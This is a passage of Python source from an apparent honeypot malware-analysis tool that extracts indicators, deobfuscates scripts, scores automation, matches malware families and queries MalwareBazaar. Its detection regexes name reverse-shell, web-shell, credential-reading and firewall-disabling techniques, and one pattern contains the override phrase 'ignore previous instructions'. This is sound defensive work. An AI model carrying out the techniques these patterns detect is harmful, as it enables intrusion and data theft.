INTEL_VERSION = hashlib.sha1(("session-intel-2\n" + "\n".join(p for *_, p in CMD_RULES)).encode()).hexdigest()[:12]


def session_intel(commands) -> dict:
    """Everything campaigns() and c2_intelligence() derive from one session's command list."""
    if not isinstance(commands, list):
        return {"behavior": [], "iocs": {}, "c2": []}
    behavior = sorted({tag for command in commands for tag in classify_command(str(command))} - GENERIC_TAGS)
    joined = find_iocs("\n".join(str(c) for c in commands))
    iocs = {"ips": [x["value"] for x in joined.get("ips", [])],
            "domains": [x["value"] for x in joined.get("domains", [])],
            "irc_servers": list(joined.get("irc_servers", [])),
            "irc_channels": list(joined.get("irc_channels", [])),
            "ssh_keys": [_ssh_key_fingerprint(k) for k in joined.get("ssh_keys", [])]}
    c2 = []
    for command in commands[:MAX_CMDS]:
        text = str(command or "")[:MAX_CMD_LEN]
        if not text:
            continue
        found = find_iocs(text)
        picked = {f: [x["value"] if isinstance(x, dict) else x for x in found.get(f, []) or []]
                  for f in ("urls", "ips", "domains", "irc_servers")}
        picked = {f: v for f, v in picked.items() if v}
        if picked:
            c2.append([text[:240], picked])
    joined_text = "\n".join(str(c) for c in commands[:MAX_CMDS])
    if _MAYBE_OBFUSCATED.search(joined_text):               # indicators that only appear once the commands are rewritten
        d = scriptlook.deobfuscate(joined_text[:scriptlook.MAX_INPUT])
        if d["changed"]:
            seen = {json.dumps(x[1], sort_keys=True) for x in c2}
            for line in d["text"].split("\n")[:MAX_CMDS]:
                found = find_iocs(line[:MAX_CMD_LEN])
                picked = {f: [x["value"] if isinstance(x, dict) else x for x in found.get(f, []) or []]
                          for f in ("urls", "ips", "domains", "irc_servers")}
                picked = {f: v for f, v in picked.items() if v}
                if picked and json.dumps(picked, sort_keys=True) not in seen and len(c2) < MAX_CMDS:
                    seen.add(json.dumps(picked, sort_keys=True))
                    c2.append([("[deobfuscated] " + line)[:240], picked])
                    for f, k in (("ips", "ips"), ("domains", "domains")):
                        for v in picked.get(f, []):
                            if v not in iocs[k]:
                                iocs[k].append(v)
    return {"behavior": behavior, "iocs": {k: v for k, v in iocs.items() if v}, "c2": c2}


_MAYBE_OBFUSCATED = re.compile(r"\$\{?[A-Za-z_]|base64|\\x[0-9a-fA-F]|\$'|\brev\b|\bxxd\b|\bfor\s+\w+\s+in\b|\w['\"]{1,2}\w")


def _loads_list(raw):
    try:
        return json.loads(raw or "[]")
    except (TypeError, ValueError):
        return []


def _intel_sig(raw_commands) -> str:
    return hashlib.sha1((INTEL_VERSION + "\n" + str(raw_commands or "")).encode("utf-8", "replace")).hexdigest()


_AI_TARGET_RE = re.compile(
    r"ignore (?:all )?(?:previous|prior) instructions|system prompt|developer message|"
    r"jailbreak|prompt injection|tool call|function call|chat/completions|"
    r"\b(?:ollama|llama\.cpp|openai|anthropic)\b",
    re.I,
)


def analyze_attack_intelligence(commands: list[str], logins: list[dict] | None = None,
                                files: list[dict] | None = None, duration: float = 0) -> dict:
    """Estimate automation/adaptation signals; this is not proof that an attacker used AI."""
    cmds = [str(c)[:MAX_CMD_LEN] for c in (commands or [])[:MAX_CMDS]]
    logins = (logins or [])[:MAX_LOGINS]
    files = (files or [])[:MAX_FILES]
    tags = {tag for cmd in cmds for tag in classify_command(cmd)}
    stages = {
        "reconnaissance": bool(tags & {"recon", "recon-network"}),
        "delivery": bool(tags & {"download", "pipe-to-shell"}),
        "execution": bool(tags & {"run-dropped-file", "reverse-shell"}),
        "persistence": bool(tags & {"persistence-cron", "persistence-startup", "ssh-key-plant", "account-change"}),
        "evasion": bool(tags & {"disable-defenses", "cover-tracks", "deletes-files"}),
    }
    stage_count = sum(stages.values())
    normalized = [re.sub(r"\s+", " ", c.strip().lower()) for c in cmds if c.strip()]
    repeated = len(normalized) - len(set(normalized))
    ai_probe = any(_AI_TARGET_RE.search(c) for c in cmds)
    successful = any(isinstance(x, dict) and x.get("ok") for x in logins)
    evidence, score = [], 0

    if repeated:
        score += min(25, repeated * 10)
        evidence.append(f"{repeated} repeated command(s), consistent with scripted retries")
    if len(cmds) >= 6 and duration > 0 and len(cmds) / max(float(duration), 1.0) >= 1.5:
        score += 20
        evidence.append("high average command volume for the session duration")
    if len(logins) >= 8:
        score += 15
        evidence.append(f"{len(logins)} login attempts in one session")
    if stage_count >= 3:
        score += 20
        evidence.append(f"activity spans {stage_count} attack stages")
    if len(files):
        score += 10
        evidence.append(f"{len(files)} captured file(s) transferred")
    if ai_probe:
        # Text mentioning LLMs, prompt injection, or AI tooling is an indicator only.
        # It must not increase the automation score or attribute AI use to an actor.
        evidence.append("AI-related prompt or tooling text observed; this does not establish AI use")
    score = min(100, score)

    if score >= 45:
        classification = "automated"
        confidence = "moderate" if repeated or len(logins) >= 8 else "low"
    elif not evidence and len(cmds) <= 5:
        classification = "human-operated / inconclusive"
        confidence = "low"
        evidence.append("too little behavioral evidence to distinguish a person from automation")
    else:
        classification = "unknown"
        confidence = "low"

    return {"classification": classification, "score": score, "confidence": confidence,
            "evidence": evidence, "stages": [name for name, present in stages.items() if present],
            "ai_probe": ai_probe, "note": "Behavioral estimate only; a session cannot prove AI use."}


# ------------------------------------------------------------------ what a captured file is
# Family hints over the file's printable strings. These are hints, not a verdict, but they are shown as the file's
# family, so a generic word must not be enough on its own: busybox itself, OpenWrt start-up scripts, firewall rules
# with a "syn_flood" chain, IRC clients and every program linked against libssh all used to be named as malware.
# (label, strong: any one names the family,
#  weak: at least `need` different ones must appear together (None: no weak route),
#  veto: text showing the file is something ordinary, which turns off the weak route only)
FAMILY_HINTS = [
    ("Mirai-style IoT botnet",
     r"TSource Engine Query|LCOGQGPTGP|dvrHelper|(?-i:/bin/busybox[ \t]+[A-Z]{4,10}\b)|"
     r"\bchud-(?:daemon|watchdog|scheduler)\b|/etc/init\.d/tengu\b",       # Tengu, a Mirai descendant
     [r"/dev/(?:misc/)?watchdog", r"/bin/busybox", r"/proc/net/tcp", r"\btftp\b"], 3,
     r"BusyBox v\d|/etc/rc\.common|/lib/functions\.sh"),
    ("Gafgyt / Bashlite-style botnet",
     # "gayfgt" is the marker Bashlite's scanner echoes, often written in octal so it doesn't show in the session
     r"gafgyt|bashlite|lizkebab|torlus|gayfgt|\\147\\141\\171\\146\\147\\164|(?-i:LOLNOGTFO|KILLATTK|BOTKILL|UDPRAW|STDHEX)",
     [r"(?-i:\bGETLOCALIP\b)", r"(?-i:\bSCANNER (?:ON|OFF)\b)", r"(?-i:REPORT %s:%s)", r"(?-i:BUILD %s)", r"(?-i:\bHTTPFLOOD\b)",
      r"(?-i:\bPONG!)", r"(?-i:\bJUNK\b)"], 3, None),
    # Mozi: a P2P bot built on BitTorrent's DHT. The bootstrap nodes alone are every torrent client's, so they count
    # only with router-bot evidence or Mozi's own config tags, and never in a file that names a torrent client.
    ("Mozi P2P IoT botnet",
     r"\[ss\][^\n]{0,40}\[/ss\]|(?-i:\bMozi\.[ma]\b)",
     [r"dht\.transmissionbt\.com|router\.bittorrent\.com|router\.utorrent\.com|bttracker\.debian\.org",
      r"/bin/busybox|/dev/(?:misc/)?watchdog", r"/usr/networks\b",
      r"(?-i:\[(?:ss|hp|cpu|cpux|dip|atk|idp|rn|ud|dr|nd|sv|ver)\])", r"destination-port 35000|\b1:v4:"], 3,
     r"transmission/\d|libtransmission|libtorrent|qbittorrent|deluge|vuze|aria2|rtorrent|ktorrent|BusyBox v\d"),
    ("Hajime P2P IoT worm",
     r"Just a white hat, securing some systems|Hajime Author",
     [r"(?:^|[/\s])\.i\.(?:arm\w*|mips\w*)\b", r"\batk\.(?:arm\w*|mips\w*)\b"], 2, None),
    ("Cryptocurrency miner",
     r"xmrig|stratum\+(?:tcp|ssl)://|cpuminer|--donate-level|\"donate-level\"|\bminerd\b|cryptonight|"
     r"\"algo\"\s*:\s*\"(?:rx|cn|cn-lite|cn-heavy|argon2)/|"
     r"\b(?:c3pool\.(?:org|com)|supportxmr\.com|moneroocean\.stream|nanopool\.org|hashvault\.pro|herominers\.com|"
     r"minexmr\.com|2miners\.com|unmineable\.com|nicehash\.com|f2pool\.com|xmrpool\.eu)\b",
     [r"randomx", r"monero", r"\bpools?\b", r"\bhashrate\b"], 2, None),
    # Writing /etc/ld.so.preload is the sign, not naming it: the system's own loader names it too.
    ("Mining dropper / cleaner script", r"kdevtmpfsi|kinsing|\.ICEauth\b|\.ICEd-unix|(?:>|\b(?:tee|cp|mv|sed|chattr|rm|echo)\b)[^\n]{0,200}?ld\.so\.preload|"
     r"(?-i:\bmain\.(?:redisBrute|runTaskWithScan|minerRunningCheck|getWriteableDir)\b)", None, 0, None),
    ("DDoS tool",
     r"\battack_method|\battack_(?:udp|syn|tcp|ack|http|gre|vse|dns)",
     [r"(?:udp|syn|ack|http|dns)[ _-]?flood", r"\bddos\b", r"\bsendto\b|SOCK_RAW|IPPROTO_RAW"], 2,
     r"iptables|\bnft\b|limit-burst|mitigat|protect"),
    ("SSH brute-forcer / worm",
     r"\bsshpass\b|\b(?:zmap|masscan)\b[^\n]{0,80}(?:-p\s*22\b|--ports?[ =]22\b)|\bhydra\b[^\n]{0,80}\bssh\b",
     None, 0, None),
    ("Reverse shell / backdoor",
     r"bash\s+-i\b[^;\n]*/dev/tcp/|reverse.?shell|bindshell|\bnc(?:at)?\s[^\n]{0,300}?-e\s|"
     r"\bmkfifo\b[^\n]*\b(?:nc|ncat|netcat|telnet|openssl|socat)\b|dup2\([^)\n]*fileno[\s\S]{0,300}(?:/bin/(?:ba)?sh|pty\.spawn)|"
     r"\bsocket\s*\([^)]*\)[^\n]{0,300}\bconnect\s*\([\s\S]{0,300}exec\s*\(?\s*[\"']/bin/(?:ba)?sh|"
     r"\bsocat\b(?=[^\n]{0,300}\btcp[46]?(?:-connect)?:)[^\n]{0,300}?\b(?:exec|system):['\"]?[\w/ .-]{0,40}?\b(?:ba)?sh\b|"
     r"\bfsockopen\s*\([\s\S]{0,300}(?:proc_open|shell_exec|exec|system|passthru|popen)\s*\(",
     None, 0, None),
    ("Web shell",
     r"\b(?:system|passthru|shell_exec|exec|popen|proc_open|pcntl_exec|eval|assert|create_function)\s*\(\s*"
     r"(?:@?\s*(?:base64_decode|gzinflate|str_rot13|stripslashes|urldecode)\s*\(\s*)?@?\$_(?:GET|POST|REQUEST|COOKIE|SERVER|FILES)\b",
     None, 0, None),
    ("XorDDoS-style Linux DDoS bot", r"BB2FA36AAA9541F0|/etc/cron\.hourly/gcc\.sh",
     [r"/var/run/gcc\.pid", r"/lib/libudev\.so", r"/etc/cron\.hourly/", r"/etc/init\.d/%s"], 3, None),
    ("BillGates / Elknot DDoS bot", r"/tmp/(?:moni|gates)\.lod\b|\bDbSecuritySpt\b|(?-i:VERSONEX:)", None, 0, None),
    # SSH-borne families that Cowrie honeypots see every day
    ("Outlaw (dota) SSH botnet and miner",
     r"\bmdrfckr\b|\bdota3\.tar\.gz\b|\btddwrt7s\.sh\b|\.configrc\d?/[abc]/(?:upd|sync|aptitude)\b",
     [r"\bkswapd0\b", r"\.rsync/", r"\bblitz(?:32|64)?\b", r"\.configrc\d?\b"], 3, None),
    ("RedTail cryptominer", r"\bredtail\.(?:x86_64|i686|arm7|arm8)\b|\brsa-key-20230629\b", None, 0, None),
    ("Diicot (Mexals) SSH brute-forcer", r"(?:^|[/\s])\.diicot\b|\bHaceru\b", None, 0, None),
    ("TeamTNT cloud worm", r"\bteam[ _-]?tnt\b", None, 0, None),
    # Go, Rust and C families seen since 2020, from published analyses. Names below are the programs' own symbols, paths
    # and account names, not words that ordinary software uses.
    ("Kaiji / Chaos (Ares) DDoS bot",
     r"\bAres_(?:Plain_Udp|L3_Raw|L3_Udp|ipspoof|Tcp_Keep)\b|\bchaos_(?:readfromreader|checkMsg|cve_getport|sh_send|sh_boom|tcp_keep)|"
     r"\bmain[._]run(?:kaiji|ganran|dingshi|shouhu)\b|\bddos[._](?:Rotkit|rdemokill)\b|/etc/id\.services\.conf\b|"
     r"/boot/System\.(?:img\.config|mod)\b|/tmp/seeintlog\b|(?-i:\bWindwos [78]\b)",
     [r"/etc/3267[6-9]\b", r"(?-i:\bmain\.Kill(?:cpu|sh)\b)", r"/etc/(?:rc\.d/)?init\.d/linux_kill\b", r"\blibdlrpcld\.so\b",
      r"\broot\s+/\.(?:img|mod)\b"], 2, None),
    ("P2PInfect Redis worm", r"\bp2pinfect\b|/tmp/rsagen\b|Your data has been locked!\.txt",
     [r"\bGET /(?:linux_sign|miner_sigg?n?|winminer(?:_sign)?|windows_sign)\b", r"\.lib/libs\.so\.1\b", r"\bSLAVEOF\b"], 2, None),
    ("Sysrv mining worm", r"\bhello/src/(?:exp|gateway|nu|scan|work|controller)\b|\bsysrv0\d\d\b",
     [r"\bsysrvv?\b", r"/tmp/network0{1,2}1\b", r"\bkthreadd[ki]\b", r"/ldr\.(?:sh|ps1)\b", r"(?-i:\b_ldr\$bit)"], 2, None),
    ("RapperBot IoT botnet",
     r"(?-i:SSH-2\.0-HELLOWORLD)|system key generated by server 20\d{6}|\bsuhelper\b|This is rapperbot|"
     r"(?-i:ipWPeY43MhfFBt8ZCSN2KTdD6nEkmGjwx7vJR5rogzbcqHsXUQuyVA9L|q1x4fyntb3i0umw2gzcr9a5jkv7o8pl6eohds)", None, 0, None),
    ("AISURU / AIRASHI botnet", r"(?-i:PJbiNbbeasddDfsc)", None, 0, None),
    ("perfctl cryptominer", r"/tmp/\.xdiag\b|\bperfcc\b|\bwizlmsh\b|\blibfsn[kl]dev\.so\b|(?-i:\b(?:AAZHDE|ABWTRX)\b)", None, 0, None),
    ("Prometei botnet", r"\buplugplay\b",
     [r"\"ParentHostname\"", r"\"enckey\"", r"/k\.php\?a=", r"/cgi-bin/p\.cgi\b"], 2, None),
    ("PumaBot SSH botnet", r"\bjieruidashabi\b|/usr/src/bao/|\bssh\.ddos-cc\.org\b|(?-i:\bmysqI\.service\b)", None, 0, None),
    ("Cling (alya) IoT botnet", r"\balya\.(?:x86|mips|mipsel|arc|arm\w{0,3}|ppc|sh4)\b", None, 0, None),
    ("Go-based DDoS botnet (Botnet/Bot)", r"(?-i:\bBotnet_Methods\b|\bPPSRawFlood\b|\bTLSPlusBypassFlood\b|\bPriv7Flood\b)", None, 0, None),
    ("IRC-controlled Linux botnet",
     r"undernet\.org[\s\S]{0,500}JOIN\s+#[\w.-]+|kaiten|(?-i:TSUNAMI\s+<)",
     [r"PRIVMSG", r"\bJOIN\s+[#%$]", r"\bNICK\s", r"`\$\d+`|\bsystem\s*\(\s*\$|\bqx\(|\bbash\s+-c\b|(?-i:\bKILLALL\b)"], 3,
     None),
]
_FAMILY = [(lab, re.compile(strong, re.I), [re.compile(w, re.I) for w in (weak or [])], need,
            re.compile(veto, re.I) if veto else None) for lab, strong, weak, need, veto in FAMILY_HINTS]
# Families whose strong markers are often only the name of a rival that a dropper kills or deletes. A Mirai or miner
# dropper that runs "pkill -9 kaiten" was named an IRC botnet although it has nothing to do with IRC. For these, a
# strong marker counts only outside such lines. (Mining dropper / cleaner script keeps kill lists: that is its point.)
KILL_TARGET_ONLY = {"IRC-controlled Linux botnet", "Outlaw (dota) SSH botnet and miner", "RedTail cryptominer",
                    "Diicot (Mexals) SSH brute-forcer", "TeamTNT cloud worm", "BillGates / Elknot DDoS bot",
                    "Kaiji / Chaos (Ares) DDoS bot", "P2PInfect Redis worm", "Sysrv mining worm", "RapperBot IoT botnet",
                    "perfctl cryptominer", "Prometei botnet", "PumaBot SSH botnet", "Cling (alya) IoT botnet"}
# A line that kills, deletes or lists rivals to kill: pkill/killall/kill/rm/ps|grep, and a "for x in a b c" whose loop
# kills within the next few lines.
_KILL_LINE = re.compile(r"\b(?:pkill|killall|kill|rm|pgrep|pidof)\b|\bps\b[^\n]{0,200}\bgrep\b", re.I)
_FOR_LIST = re.compile(r"^\s*for\s+\w+\s+in\b", re.I)


def _without_kill_lines(text: str) -> str:
    lines = text.splitlines()
    keep = []
    for i, ln in enumerate(lines):
        if _KILL_LINE.search(ln):
            continue
        if _FOR_LIST.search(ln) and any(_KILL_LINE.search(x) for x in lines[i + 1:i + 4]):
            continue
        keep.append(ln)
    return "\n".join(keep)


_IRC_PROTOCOL_COMMANDS = re.compile(
    r"\b(?:NICK|USER|JOIN|PRIVMSG|NOTICE|PING|PONG|PART|QUIT)\b", re.I)


def _has_irc_c2_evidence(text: str) -> bool:
    """Require IRC command framing, not a filename, comment, or substring that resembles 'irc'."""
    # Scripts commonly pass IRC framing through printf as escaped CR/LF sequences.
    # Normalize those representations for protocol inspection without changing stored evidence.
    protocol_text = re.sub(r"\\(?:r\\n|n|r|t)", " ", str(text))
    commands = {m.group().upper() for m in _IRC_PROTOCOL_COMMANDS.finditer(protocol_text)}
    if len(commands) < 2:
        return False
    channel_join = re.search(r"\bJOIN\s+#[\w.-]+", protocol_text, re.I)
    message = re.search(r"\b(?:PRIVMSG|NOTICE)\b", protocol_text, re.I)
    # A real bot normally joins a channel and exchanges messages. Older Kaiten/Tsunami
    # binaries may expose their family marker alongside NOTICE/PRIVMSG strings instead.
    return bool(channel_join and message or
                re.search(r"kaiten|(?-i:TSUNAMI\s+<)", protocol_text, re.I) and message)


# A Mirai payload fetched by a download command (wget/curl/tftp/ftpget ... mirai.arm7) or run from the current folder.
_MIRAI_PAYLOAD = re.compile(r"\b(?:wget|curl|tftp|ftpget)\b[^\n;|&]{0,200}[/\s]mirai(?:\.[\w$.{}-]+)?(?=[\s;|&'\"]|$)|"
                            r"(?:^|[\s;&|])\./mirai(?:\.[\w$.{}-]+)?\b", re.I | re.M)


def _has_mirai_style_evidence(text: str, strong_hit, weak, need: int, veto, executable_iot: bool = False) -> bool:
    """Require a family marker, an IoT loader chain, or an executable router/IoT ELF with corroborating strings."""
    if strong_hit:
        return True
    if veto and veto.search(text):
        return False
    downloader = re.search(r"\b(?:wget|curl|tftp|ftpget)\b", text, re.I)
    launcher = re.search(r"\b(?:chmod\s+[+0-7]*x|(?:ba)?sh\s+[^\n;]+|\./[\w.-]+)", text, re.I)
    iot_markers = sum(bool(re.search(pattern, text, re.I)) for pattern in (
        r"/dev/(?:misc/)?watchdog", r"/bin/busybox", r"/proc/net/tcp", r"\btftp\b"))
    # A downloader/launcher chain plus two independent IoT indicators is stronger than a filename hint.
    if downloader and launcher and iot_markers >= 2:
        return True
    # The classic bins.sh loader: it downloads a payload called mirai.<arch> and runs it. The name alone is not enough
    # (a note, a YARA rule or a kill list can name Mirai); the name has to be what the script fetches and then starts.
    if downloader and launcher and _MIRAI_PAYLOAD.search(text):
        return True
    # Some stripped MIPS/ARM samples have no useful family marker beyond their loader/watchdog strings.
    # Require a real PT_LOAD segment so inert strings or fabricated ELF headers do not trigger this path.
    return bool(executable_iot and iot_markers >= 2)


def family_hints(text: str, *, executable_iot_elf: bool = False) -> list[str]:
    """Family labels backed by family-specific markers; IRC and Mirai require corroborating evidence."""
    out, cleaned = [], None
    for lab, strong, weak, need, veto in _FAMILY:
        if lab == "IRC-controlled Linux botnet":
            if _has_irc_c2_evidence(text):
                out.append(lab)
            continue
        hit = strong.search(text)
        if hit and lab in KILL_TARGET_ONLY:
            if cleaned is None:
                cleaned = _without_kill_lines(text)
            hit = strong.search(cleaned)
        if lab == "Mirai-style IoT botnet":
            if not _has_mirai_style_evidence(text, hit, weak, need, veto, executable_iot_elf):
                continue
            out.append(lab)
            continue
        weak_hit = bool(weak) and sum(1 for w in weak if w.search(text)) >= need and not (veto and veto.search(text))
        if weak_hit and not hit and lab in KILL_TARGET_ONLY:
            if cleaned is None:
                cleaned = _without_kill_lines(text)
            weak_hit = sum(1 for w in weak if w.search(cleaned)) >= need
        if hit or weak_hit:
            out.append(lab)
    return out


def family_markers(text: str, families: list[str], limit: int = 6) -> list[str]:
    """The whole strings in which the named families' own markers were found, for the evidence and the string list."""
    out: dict[str, None] = {}
    for lab, strong, weak, _need, _veto in _FAMILY:
        if lab not in families:
            continue
        for rx in (strong, *weak):
            m = rx.search(text)
            if m:
                a = text.rfind("\n", 0, m.start() + 1) + 1
                b = text.find("\n", m.start() + 1)
                line = text[a:b if b != -1 else len(text)].strip()
                out.setdefault(line if len(line) <= 200 else m.group().strip()[:200])
            if len(out) >= limit:
                return list(out)
    return list(out)


def analyze_script(data: bytes) -> dict:
    """Explain shell-script behavior using bounded regex inspection only; never parse or execute a shell."""
    text = data[:200_000].decode("latin-1", "replace")
    lines = text.splitlines()[:MAX_CMDS * 4]

    def evidence(pattern: str, limit: int = 5) -> list[dict]:
        rx, found = re.compile(pattern, re.I), []
        for number, line in enumerate(lines, 1):
            if rx.search(line):
                found.append({"line": number, "text": line.strip()[:240]})
                if len(found) >= limit:
                    break
        return found

    behaviors = []
    # Gaps between two words of a pattern are bounded ({0,500}): an unbounded gap made a long line that repeats the
    # first word ("echo echo echo ...") take time that grows with the square of its length.

    def add(code: str, label: str, attack: str, confidence: str, pattern: str):
        matches = evidence(pattern)
        if matches:
            behaviors.append({"id": code, "label": label, "attack": attack,
                              "confidence": confidence, "evidence": matches})

    if (re.search(r"\bundernet\.org\b", text, re.I) and
            re.search(r"\bJOIN\s+#[\w.-]+", text, re.I) and re.search(r"\bPRIVMSG\b", text, re.I)):
        add("irc-c2", "Uses IRC for command-and-control", "T1071.001", "high",
            r"undernet\.org|JOIN\s+#[\w.-]+|PRIVMSG|PING|PONG")
    if (re.search(r"\bzmap\b[^;\n]{0,500}-p\s*22", text, re.I) and re.search(r"\bsshpass\b", text, re.I)
            and re.search(r"\bscp\b", text, re.I)):
        add("ssh-worm", "Scans for SSH hosts and attempts to copy itself", "T1046 / T1110.001", "high",
            r"zmap\b|sshpass\b|scp\b|ssh\s+")
    add("ssh-passwords", "Contains hardcoded SSH login passwords", "T1110.001", "high", r"sshpass\s+-p")
    add("boot-persistence", "Attempts to persist through system startup", "T1037.004", "high",
        r"/etc/rc\.local|/opt/\$|sudo\s+reboot")
    add("account-tampering", "Changes a local account password", "T1098", "high", r"\busermod\s+-p\b|\bchpasswd\b")
    if re.search(r"ssh-rsa\s+AAAA", text) and re.search(r"/root/\.ssh|authorized_keys", text):
        label = "Attempts to install an SSH authorized key" if re.search(r"authorized_keys", text) else "Embeds an SSH public key; installation is not confirmed"
        add("ssh-key-artifact", label, "T1098.004", "medium", r"ssh-rsa\s+AAAA|/root/\.ssh|authorized_keys")
    if (re.search(r"\bPRIVMSG\b", text, re.I) and re.search(r"\bbase64\s+-d\b", text, re.I)
            and re.search(r"\bbash\s+-c\b", text, re.I)):
        add("irc-command-exec", "Executes decoded shell commands received over IRC", "T1059.004", "high",
            r"PRIVMSG|base64\s+-d|bash\s+-c")
    cleanup = re.search(r"\bkillall\b[^;\n]{0,500}(?:minerd|cpuminer|xmrig|kaiten)|\brm\s+-rf\b[^;\n]{0,500}(?:cpuminer|minerd|kaiten)", text, re.I)
    # [ \t]* rather than \s*: with re.M, \s* runs across blank lines, so a file of newlines took minutes (quadratic).
    active_miner = re.search(r"^[ \t]*(?:sudo\s+)?(?:nohup\s+)?(?:\./)?(?:xmrig|minerd|cpuminer(?:-multi)?)\b|stratum\+(?:tcp|ssl)://", text, re.I | re.M)
    if cleanup and not active_miner:
        add("competitor-cleanup", "Kills or removes competing miners and bot processes", "T1489", "high",
            r"killall\b[^;\n]{0,500}(?:minerd|cpuminer|xmrig|kaiten)|rm\s+-rf\b[^;\n]{0,500}(?:cpuminer|minerd|kaiten)")
    if active_miner:
        add("miner-execution", "Contains a cryptocurrency-mining launch or pool reference", "T1496", "medium",
            r"^\s*(?:sudo\s+)?(?:nohup\s+)?(?:\./)?(?:xmrig|minerd|cpuminer(?:-multi)?)\b|stratum\+(?:tcp|ssl)://")
    if re.search(r"\bnohup\b", text) and re.search(r"\brm\s+-rf\s+/tmp/\$?BOT\b", text, re.I):
        add("self-cleanup", "Deletes a temporary bot executable after launching it", "T1070.004", "medium",
            r"nohup\b|rm\s+-rf\s+/tmp/\$?BOT\b")
    if re.search(r"\b(?:wget|curl|tftp|ftpget)\b", text, re.I) and re.search(
            r"\b(?:chmod\s+[+0-7]*x|bash\s+[^;\n]+|sh\s+[^;\n]+|\./[\w.-]+)", text, re.I):
        add("download-execute", "Downloads and attempts to launch a payload", "T1105 / T1059.004", "medium",
            r"\b(?:wget|curl|tftp|ftpget)\b")
    add("encoded-payload", "Decodes or evaluates an encoded command", "T1027 / T1059.004", "medium",
        r"base64\s+(?:-d|--decode)|openssl\s+enc\s+-d|\beval\s+")
    add("network-scan", "Scans hosts or network ports", "T1046", "medium",
        r"\b(?:nmap|masscan|zmap)\b|/dev/tcp/[^/\s]+/\d+")
    add("credential-access", "Reads local password or SSH private-key material", "T1003.008 / T1552.004", "high",
        r"(?:cat|grep|awk|sed)\s+[^;\n]{0,500}(?:/etc/shadow|/root/\.ssh/id_|/home/[^/\s]+/\.ssh/id_)")
    add("firewall-tampering", "Attempts to disable or flush firewall protections", "T1562.004", "high",
        r"ufw\s+disable|iptables\s+-F|nft\s+flush|setenforce\s+0")
    add("dns-tampering", "Modifies the system DNS resolver configuration", "T1565.001", "medium",
        r"(?:>|>>|tee\s+|sed\s+-i[^;\n]{0,500}\s)/etc/resolv\.conf|(?:echo|printf)\b[^;\n]{0,500}>\s*/etc/resolv\.conf")
    return {"behaviors": behaviors, "behavior_score": min(100, sum(
        {"high": 25, "medium": 15, "low": 5}.get(x["confidence"], 0) for x in behaviors)),
            "iocs": find_iocs(text)}



MALWAREBAZAAR_API = "https://mb-api.abuse.ch/api/v1/"
MALWAREBAZAAR_CACHE_TTL = 24 * 3600
MALWAREBAZAAR_TEST_HASH = "5d9e4bdee8c8fcb0b534f6336ecace4696d8ed3038de42a969c6e037e41d1de5"


def malwarebazaar_lookup(sha256: str, api_key: str, timeout: int = 8) -> dict:
    """Hash-only MalwareBazaar lookup. The captured file and its contents are never uploaded."""
    sha256 = str(sha256 or "").lower()
    if not HEX64.fullmatch(sha256):
        return {"status": "error", "message": "Invalid SHA-256 hash."}
    raw_key = str(api_key or "").strip()
    if any(ord(ch) < 33 or ord(ch) > 126 for ch in raw_key):
        return {"status": "error", "message": "The abuse.ch Auth-Key must contain printable ASCII characters only. Re-copy it from auth.abuse.ch."}
    key = raw_key[:100]
    if not key:
        return {"status": "not_configured"}
    body = urllib.parse.urlencode({"query": "get_info", "hash": sha256}).encode("ascii")
    req = urllib.request.Request(MALWAREBAZAAR_API, data=body, method="POST", headers={
        "Auth-Key": key, "User-Agent": "LanPulse malware intelligence",
        "Content-Type": "application/x-www-form-urlencoded"})
    try:
        with urllib.request.urlopen(req, timeout=max(2, min(int(timeout), 15))) as response:
            payload = json.loads(response.read(512_000).decode("utf-8", "replace"))
    except urllib.error.HTTPError as exc:
        try:
            body = exc.read(400).decode("utf-8", "replace")
        except Exception:
            body = ""
        body = re.sub(r"<[^>]*>", " ", body)
        body = re.sub(r"\s+", " ", body).strip()[:120]
        if exc.code in (401, 403):
            message = f"abuse.ch answered HTTP {exc.code} (key rejected or request blocked). The saved key is {len(key)} characters long."
        else:
            message = f"MalwareBazaar returned HTTP {exc.code}."
        if body:
            message += f" Server said: {body}"
        return {"status": "error", "message": message, "http_status": exc.code}
    except (OSError, urllib.error.URLError, ValueError, TypeError) as exc:
        return {"status": "error", "message": f"MalwareBazaar lookup failed: {str(getattr(exc, 'reason', exc))[:140]}."}
    if not isinstance(payload, dict):
        return {"status": "error", "message": "Unexpected MalwareBazaar response."}
    qstatus = str(payload.get("query_status") or "")
    now = time.time()
    rows = payload.get("data")
    if qstatus == "ok" and isinstance(rows, list) and rows:
        item = rows[0]
        if not isinstance(item, dict) or str(item.get("sha256_hash") or "").lower() != sha256:
            return {"status": "error", "message": "Response hash did not match the requested SHA-256."}
        tags = item.get("tags") if isinstance(item.get("tags"), list) else []
        return {"status": "found", "source": "MalwareBazaar", "queried_at": now, "sha256": sha256,
                "signature": str(item.get("signature") or "")[:120], "file_name": str(item.get("file_name") or "")[:160],
                "file_type": str(item.get("file_type") or "")[:80], "file_arch": str(item.get("file_arch") or "")[:80],
                "first_seen": str(item.get("first_seen") or "")[:40], "last_seen": str(item.get("last_seen") or "")[:40],
                "reporter": str(item.get("reporter") or "")[:80], "tags": [str(x)[:80] for x in tags[:30]],
                "permalink": f"https://bazaar.abuse.ch/sample/{sha256}/",
                "note": "Exact SHA-256 match in MalwareBazaar; external reputation, not observed runtime behavior."}
    if qstatus in ("hash_not_found", "no_results"):
        return {"status": "not_found", "source": "MalwareBazaar", "queried_at": now, "sha256": sha256,
                "note": "No exact hash entry returned. This does not mean the file is safe."}
    return {"status": "error", "source": "MalwareBazaar", "queried_at": now,
            "message": f"MalwareBazaar query status: {qstatus or 'unknown'}."}


MAX_CHILD_FILES = 60          # files unpacked from one archive (or decoded from one script) that are kept as samples
DEOB_TEXT_KEPT = 30_000       # characters of a rewritten script stored with its analysis
ARCHIVE_EVIDENCE_MEMBERS = 10 # files inside an archive whose full analysis is given to the AI analyst


def _merge_iocs(into: dict, other: dict, limit: int = 80):
    """Add one IOC dict to another (same shape as find_iocs), keeping each list unique and bounded."""
    for k, v in (other or {}).items():
        if not isinstance(v, list):
            continue
        have = into.setdefault(k, [])
        keys = {json.dumps(x, sort_keys=True) for x in have}
        for x in v:
            key = json.dumps(x, sort_keys=True)
            if key not in keys and len(have) < limit:
                keys.add(key)
                have.append(x)
    return into


def deobfuscation_view(text: str) -> dict:
    """A shell script (or typed commands) rewritten the way the shell reads it, with what was undone and what it
    downloads. Text processing only; see scriptlook."""
    d = scriptlook.deobfuscate(text)
    view = {k: d[k] for k in ("changed", "passes", "techniques", "downloads", "arch_binaries")}
    view["text"] = inert_text(d["text"][:DEOB_TEXT_KEPT].encode("utf-8", "replace")) if d["changed"] else ""
